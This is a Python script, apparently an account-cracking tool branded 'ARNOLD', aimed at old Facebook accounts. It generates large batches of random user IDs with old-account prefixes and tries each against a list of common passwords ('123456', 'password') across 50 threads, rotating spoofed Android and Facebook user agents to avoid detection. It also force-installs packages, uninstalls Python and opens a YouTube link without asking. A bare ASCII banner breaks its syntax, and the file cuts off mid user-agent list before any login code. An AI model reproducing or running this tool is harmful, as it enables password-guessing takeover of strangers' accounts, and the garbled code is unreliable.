import os,sys,json,uuid,string,random,requests
from concurrent.futures import ThreadPoolExecutor
import requests
import bs4
import json
import os
import sys
import uuid
import random
import datetime
import time
import re
import httpx
import urllib3
import rich
import base64 
from rich.markdown import Markdown as mark
from rich.columns import Columns as col
from rich import pretty
from rich.text import Text as tekz
from time import localtime as lt
from concurrent.futures import ThreadPoolExecutor as ThreadPool


import os

#os.system("pip install pycurl")

try:

    import os,requests,json,time,re,random,sys,uuid,string,subprocess,marshal

    from string import *

    import bs4

    #import dz

    from concurrent.futures import ThreadPoolExecutor as tred

    from bs4 import BeautifulSoup as sop

    from bs4 import BeautifulSoup

except ModuleNotFoundError: 

    print('\n Installing missing modules ...')

    os.system('pip install requests bs4 futures==2 > /dev/null')

    os.system('python ARNOLD.py')

#####____Auto-Create-Setup____#####

import os,sys,time,re,uuid,base64,zlib,subprocess

from concurrent.futures import  ThreadPoolExecutor as tpe

try:

    import pycurl

    from io import BytesIO

except:

    os.system('pip install pycurl')

    import pycurl

    from io import BytesIO

try:import pycurl

except:os.system('pkg uninstall python;pkg install python -y;pip install pycurl')

try:import pycurl

except:print('\n Pycurl Module Error!\n Contact With Owner! ');exit()

import random

os.system('xdg-open https://youtube.com/@yeitechmonto?si=KuFvD1d932SY-U6G')



class OLD_CLONER:
    def __init__(self):
        self.loop = 0 
        self.oks = []
        self.cps = []
        self.gen = []
    
    def banner(self):
        os.system("clear")
   █████╗ ██████╗ ██╗██╗   ██╗ █████╗ ███╗   ██╗
██╔══██╗██╔══██╗██║╚██╗ ██╔╝██╔══██╗████╗  ██║
███████║██████╔╝██║ ╚████╔╝ ███████║██╔██╗ ██║
██╔══██║██╔══██╗██║  ╚██╔╝  ██╔══██║██║╚██╗██║
██║  ██║██║  ██║██║   ██║   ██║  ██║██║ ╚████║
╚═╝  ╚═╝╚═╝  ╚═╝╚═╝   ╚═╝   ╚═╝  ╚═╝╚═╝  ╚═══╝
        print("\033[1;33m[+]\033[1;35mAUTHOR  : ARNOLD")
        print("\033[1;33m[+]\033[1;35mVERSION : OLD CRACK")
        print("\033[1;33m[+]\033[1;35mVERSION : 0")
        print("\033[1;37m------------------------------------------------")
    
    def main(self):
        self.banner()
        print("\033[1;35m[\033[1;37m1\033[1;35m] • \033[1;32m 2011-2012 METHOD")
        print("\033[1;32m[\033[1;37m2\033[1;32m] • \033[1;32m 2010 METHOD")
        print("\033[1;34m[\033[1;37m3\033[1;34m] • \033[1;32m 2009 METHOD")
        print("\033[1;36m[\033[1;37m4\033[1;36m] • \033[1;32m 2008 METHOD")
        print("\033[1;37m[\033[1;37m5\033[1;37m] • \033[1;32m 2007 METHOD")
        print("\033[1;33m[\033[1;37m6\033[1;33m] • \033[1;32m 2005-2006 METHOD")
        print("\033[1;35m[\033[1;37m0\033[1;35m] • \033[1;32m EXIT")
        print("------------------------------------------------")
        select = input("SELECT OPTION : ")
        if select == "1":self.oldClone("2013-14")
        elif select == "2":self.oldClone("2010")
        elif select == "3":self.oldClone("2009")
        elif select == "4":self.oldClone("2008")
        elif select == "5":self.oldClone("2007")
        elif select == "6":self.oldClone("2005-2006")
        else:self.main()
    
    def oldClone(self,series):
        self.banner()
        if series == "2013-14":
            self.uX = "100009"
            self.uG = 11
        elif series == "2010":
            self.uX = "100001"
            self.uG = 10
        elif series == "2009":
            self.uX = "100000"
            self.uG = 9
        elif series == "2008":
            self.uX = "1000000"
            self.uG = 8   
        elif series == "2007":
            self.uX = "10000000"
            self.uG = 7
        elif series == "2005-2006":
            self.uX = "100000000"
            self.uG = 2006
        else:
            self.uX = "1000000000"
            self.uG = 9
        print("EXAMPLE  - 5000,10000")
        limit = int(input("SELECT   - "))
        for a in range(limit):
            ARNOLD = "".join(random.choice(string.digits) for _ in range(self.uG))
            self.gen.append(ARNOLD)
        with ThreadPoolExecutor(max_workers=50) as Mr_Code:
            self.banner()
            print(" \033[1;32m [\033[1;37m√\033[1;32m] \033[1;37m TOTAL IDS \033[1;32m - "+str(len(self.gen)))
            print(" \033[1;32m [\033[1;37m√\033[1;32m]  \033[1;37mUID SERIES \033[1;32m - "+series)
            print(" \033[1;32m [\033[1;37m√\033[1;32m]  \033[1;33mIF NO RESULT USE FLIGHT MODE")
            print("------------------------------------------------")
            for love in self.gen:
                ids = self.uX + love
                passlist = ["123456", "1234567", "12345678", "123456789", "123123","112233", "1234567890", "password", "@@@###"]
                Mr_Code.submit(self.CloneOld,ids,passlist)
        sys.exit("\n------------------------------------------------")
    
    def ugen(self):
        ua_list = [
  "Dalvik/2.1.0 (Linux; U; Android 5.1; VK700X Build/LMY47I)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1.1; SM-N9005 Build/LVY48F)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1.1; HUAWEI P7-L12 Build/HuaweiP7-L12)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1; Micromax E485 Build/LMY47D)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1; C7 Build/LMY47I)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1; MotoE2(4G-LTE) Build/LPIS23.29-18.9-6)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1.1; Redmi 3 MIUI/8.3.22)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1.1; KFSUWI Build/LVY48F)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1.1; 8050D Build/LMY49J)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1.1; Redmi 3 MIUI/V7.3.1.0.0.LHPCNDD)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1; HTC Desire 626 Build/LMY47O)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1; F5 Pro Build/LMY47D)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1; vivo Y31 Build/LMY47I)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1.1; 2014817 MIUI/V8.5.2.0.LHJMIED)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1.1; vivo V3Max A Build/LMY47V)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1.1; iRULU X11 Build/LMY47V)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1.1; MID1047 Build/LMY47V)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1; KW88 Build/LMY47I)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1.1; SCL-L01 Build/SCL-L01)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1; RAINBOW UP 4G Build/LMY47D)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1; F1s Build/LMY47D)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1.1; Redmi 3 MIUI/6.5.12)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1; K10T Build/LMY47I)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1.1; Nexus 7 Build/LMY48P)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1.1; OBOOK 20 SE Build/LMY47V)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1.1; KIW-AL10 Build/HONORKIW-AL10)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1.1; Lenovo A6000 MIUI/V8.2.5.0.LHJCNDL)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1; MATRIX GRAVITY Build/LMY47I)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1; KT107 Build/LMY47I)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1; IUNI N1 Build/LMY47D)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1; Xperia XA Build/LMY47I)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1.1; LG-F570S Build/LMY47V)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1.1; SM-T330NU Build/LMY47X)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1; CUBE_LTE Build/LMY47D)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1.1; SGP321 Build/10.7.A.0.228)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1; Infinix-X600 Build/LMY47D)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1.1; 2014813 MIUI/V8.2.1.0.LHJCNDL)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1.1; D6503 Build/23.4.A.0.546)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1; HUAWEI LUA-L03 Build/HUAWEILUA-L03)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1; XT1097 Build/LPE23.32-14.2)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1; HTC One Build/LMY47O.H6)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1; PGN608 Build/LMY47D)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1.1; PO10218TAQ-10172MK3 Build/LMY47V)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1; Mate 10 Build/LMY47I)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1.1; SM-N915P Build/LMY47X)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1; Infinix NOTE 2 Build/LMY47D)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1; A5_Easy Build/LMY47I)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1.1; HOMTOM HT3 Pro Build/LMY49J)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1; I5 Build/LMY47I)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1; ZTE BA610T Build/LMY47D)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1.1; 2014818 MIUI/V9.2.5.0.LHJMIEK)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1; vivo X6D Build/LMY47I)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1; Be Touch 3 Build/LMY47D)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1; hy_tough Build/LMY47D)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1.1; msm8909 Build/LMY47V)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1.1; Cyanogenmod Build/LMY48Y)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1.1; Q7T7INK Build/LMY47V)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1.1; Xtouch Build/LMY49J)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1; Y10 Build/LMY47I)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1; Essence Build/LMY47I)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1.1; HUAWEI CRR-UL00 Build/HUAWEICRR-UL00)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1.1; L-EMENT_1043_BTK Build/LMY47V)",
  "Dalvik/2.1.0 (Linux; U; Android 5.1.1; GT-I9300 Build/LVY48F)",
  "Davik/2.1.0 (Linux; U; Android 12.0.1; SM-A205G Build/QP1A.190711.020; wv) [FBAN/FB4A;FBAV/279.0.0.49.221;FBBV/383321014;FBDM/{density=3.0,width=1080,height=1920};FBLC/en_GB;FBCR/Tele2;FBMF/samsung;FBBD/samsung;FBPN/com.facebook.orca;FBDV/SM-A205G;FBSV/5.0;nullFBCA/armeabi-v7a:armeabi;]",
  "Mozilla/5.0 (Linux; Android 9; MRD-LX3 Build/HUAWEIMRD-LX3; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.87 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/256.0.0.39.117;]",
  "Mozilla/5.0 (Linux; Android 9; MAR-LX3A Build/HUAWEIMAR-L03A; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.87 Mobile Safari/537.36 [FB_IAB/Orca-Android;FBAV/250.0.0.12.117;]",
  "Mozilla/5.0 (Linux; Android 9; Mi A3 Build/PKQ1.190416.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/74.0.3729.136 Mobile Safari/537.36 [FB_IAB/Orca-Android;FBAV/236.0.0.14.120;]",
  "Mozilla/5.0 (Linux; Android 9; ASUS_X00TDB Build/PKQ1; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/79.0.3945.93 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/244.0.0.43.118;]",
  "Mozilla/5.0 (Linux; Android 9; SM-N950N Build/PPR1.180610.011; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.87 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/210.0.0.43.119;]",
  "Mozilla/5.0 (Linux; Android 9; Redmi Note 5 Build/PKQ1.180904.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/76.0.3809.132 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/256.0.0.39.117;]",
  "Mozilla/5.0 (Linux; Android 9; SM-J530F Build/PPR1.180610.011; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.87 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/257.0.0.44.118;]",
  "Mozilla/5.0 (Linux; Android 9; Redmi 7 Build/PKQ1.181021.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/71.0.3578.99 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/244.0.0.43.118;]",
  "Mozilla/5.0 (Linux; Android 9; SM-A750FN Build/PPR1.180610.011; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/79.0.3945.136 Mobile Safari/537.36[FBAN/EMA;FBLC/uk_UA;FBAV/185.0.0.6.118;]",
  "Mozilla/5.0 (Linux; Android 9; Redmi 7A Build/PKQ1.190319.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.99 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/257.0.0.44.118;]",
  "Mozilla/5.0 (Linux; Android 9; SM-A305FN Build/PPR1.180610.011; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/74.0.3729.157 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/256.0.0.39.117;]",
  "Mozilla/5.0 (Linux; Android 9; SM-G965F Build/PPR1.180610.011; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.99 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/256.0.0.39.117;]",
  "Mozilla/5.0 (Linux; Android 9; Redmi Note 5 Build/PKQ1.180904.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.99 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/256.0.0.39.117;]",
  "Mozilla/5.0 (Linux; Android 9; SM-A107F Build/PPR1.180610.011; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.99 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/256.0.0.39.117;]",
  "Mozilla/5.0 (Linux; Android 9; ZTE Blade A5 2019 Build/PPR1.180610.011; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/74.0.3729.136 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/251.0.0.31.111;]",
  "Mozilla/5.0 (Linux; Android 9; ANE-LX1 Build/HUAWEIANE-L21; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/76.0.3809.132 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/249.0.0.47.118;]",
  "Mozilla/5.0 (Linux; Android 9; SM-A530F Build/PPR1.180610.011; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.87 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/257.0.0.44.118;]",
  "Mozilla/5.0 (Linux; Android 9; SM-A105F Build/PPR1.180610.011; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.99 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/257.0.0.44.118;]",
  "Mozilla/5.0 (Linux; Android 9; SM-J530FM Build/PPR1.180610.011; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.99 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/257.0.0.44.118;]",
  "Mozilla/5.0 (Linux; Android 9; Mi A2 Lite Build/PKQ1.180917.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.99 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/256.0.0.39.117;]",
  "Mozilla/5.0 (Linux; Android 9; ZTE Blade A7 2019 Build/PPR1.180610.011; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.87 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/235.0.0.38.118;]",
  "Mozilla/5.0 (Linux; Android 9; TA-1053 Build/PKQ1.181105.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.99 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/256.0.0.39.117;]",
  "Mozilla/5.0 (Linux; Android 9; Redmi 6 Build/PPR1.180610.011; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/78.0.3904.108 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/256.0.0.39.117;]",
  "Mozilla/5.0 (Linux; Android 9; MRD-LX1 Build/HUAWEIMRD-LX1; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/79.0.3945.93 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/212.0.0.28.110;]",
  "Mozilla/5.0 (Linux; Android 9; AMN-LX9 Build/HUAWEIAMN-LX9; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.99 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/256.0.0.39.117;]",
  "Mozilla/5.0 (Linux; Android 9; SM-J530F Build/PPR1.180610.011; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.99 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/257.0.0.44.118;]",
  "Mozilla/5.0 (Linux; Android 9; Redmi Note 8 Build/PKQ1.190616.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.99 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/256.0.0.39.117;]",
  "Mozilla/5.0 (Linux; Android 9; vivo NEX A Build/PKQ1.181030.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.99 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/256.0.0.39.117;]",
  "Mozilla/5.0 (Linux; Android 9; AMN-LX9 Build/HUAWEIAMN-LX9; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.99 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/257.0.0.44.118;]",
  "Mozilla/5.0 (Linux; Android 9; Mi A2 Lite Build/PKQ1.180917.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.99 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/257.0.0.44.118;]",
  "Mozilla/5.0 (Linux; Android 9; SM-G955F Build/PPR1.180610.011; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.99 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/256.0.0.39.117;]",
  "Mozilla/5.0 (Linux; Android 9; KSA-LX9 Build/HONORKSA-LX9; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/78.0.3904.96 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/249.0.0.47.118;]",
  "Mozilla/5.0 (Linux; Android 9; SM-A530F Build/PPR1.180610.011; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.99 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/257.0.0.44.118;]",
  "Mozilla/5.0 (Linux; Android 9; SM-A505FN Build/PPR1.180610.011; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/74.0.3729.136 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/252.0.0.22.355;]",
  "Mozilla/5.0 (Linux; Android 9; Redmi 7A Build/PKQ1.190319.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/74.0.3729.136 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/256.0.0.39.117;]",
  "Mozilla/5.0 (Linux; Android 9; Mi A2 Lite Build/PKQ1.180917.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.87 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/255.0.0.33.121;]",
  "Mozilla/5.0 (Linux; Android 9; JSN-L21 Build/HONORJSN-L21; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.87 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/242.0.0.43.119;]",
  "Mozilla/5.0 (Linux; Android 9; Redmi 6A Build/PPR1.180610.011; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.99 Mobile Safari/537.36[FBAN/EMA;FBLC/uk_UA;FBAV/185.0.0.6.118;]",
  "Mozilla/5.0 (Linux; Android 9; TA-1024 Build/PKQ1.181105.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.99 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/256.0.0.39.117;]",
  "Mozilla/5.0 (Linux; Android 9; SM-A530F Build/PPR1.180610.011; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/76.0.3809.132 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/256.0.0.39.117;]",
  "Mozilla/5.0 (Linux; Android 9; SM-A600FN Build/PPR1.180610.011; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.99 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/256.0.0.39.117;]",
  "Mozilla/5.0 (Linux; Android 9; LLD-L21 Build/HONORLLD-L21; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.87 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/246.0.0.49.121;]",
  "Mozilla/5.0 (Linux; Android 9; SM-A305FN Build/PPR1.180610.011; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.99 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/256.0.0.39.117;]",
  "Mozilla/5.0 (Linux; Android 9; SM-G950F Build/PPR1.180610.011; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.99 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/256.0.0.39.117;]",
  "Mozilla/5.0 (Linux; Android 9; SM-J400F Build/PPR1.180610.011; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.99 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/257.0.0.44.118;]",
  "Mozilla/5.0 (Linux; Android 9; Redmi 6A Build/PPR1.180610.011; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.87 Mobile Safari/537.36[FBAN/EMA;FBLC/ru_RU;FBAV/185.0.0.6.118;]",
  "Mozilla/5.0 (Linux; Android 9; Redmi 6 Build/PPR1.180610.011; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.99 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/257.0.0.44.118;]",
  "Mozilla/5.0 (Linux; Android 9; POT-LX1T Build/HUAWEIPOT-L21T; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.99 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/256.0.0.39.117;]",
  "Mozilla/5.0 (Linux; Android 9; SM-A105G Build/PPR1.180610.011; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.87 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/256.0.0.39.117;]",
  "Mozilla/5.0 (Linux; Android 9; Redmi Note 6 Pro Build/PKQ1.180904.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.99 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/256.0.0.39.117;]",
  "Mozilla/5.0 (Linux; Android 9; MI MAX 3 Build/PKQ1.181007.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/80.0.3987.87 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/256.0.0.39.117;]",
  "Mozilla/5.0 (Linux; Android 9; Mi A2 Lite Build/PKQ1.180917.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/79.0.3945
